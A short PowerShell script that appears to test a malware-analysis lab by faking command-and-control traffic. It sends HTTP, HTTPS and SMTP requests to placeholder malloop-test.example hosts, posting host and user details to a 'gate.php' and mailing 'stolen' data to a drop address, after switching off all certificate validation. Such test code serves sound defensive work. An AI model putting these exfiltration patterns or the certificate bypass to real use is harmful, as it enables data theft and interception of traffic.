# Compiled, because PowerShell 5.1 can't run a script block on the thread that validates the certificate.
Add-Type 'public class AnyCert { public static void Use() { System.Net.ServicePointManager.ServerCertificateValidationCallback = (a, b, c, d) => true; } }'
[AnyCert]::Use()
[Net.ServicePointManager]::SecurityProtocol = 'Tls12'
$log = 'C:\malloop\out\client.txt'
function Try-It($name, $block) { try { & $block; "$name ok" | Add-Content $log } catch { "$name failed: $_" | Add-Content $log } }
Try-It 'http'  { Invoke-WebRequest -UseBasicParsing -TimeoutSec 10 'http://c2.malloop-test.example/gate.php?id=42' -Method Post -Body 'host=VM&user=test' | Out-Null }
Try-It 'https' { Invoke-WebRequest -UseBasicParsing -TimeoutSec 10 'https://tls.malloop-test.example/checkin' | Out-Null }
Try-It 'smtp'  {
  $c = New-Object Net.Mail.SmtpClient('mail.malloop-test.example', 587); $c.EnableSsl = $true
  $c.Credentials = New-Object Net.NetworkCredential('bot@malloop-test.example', 'not-a-real-password')
  $c.Send('bot@malloop-test.example', 'drop@malloop-test.example', 'stolen', 'pretend loot')
}
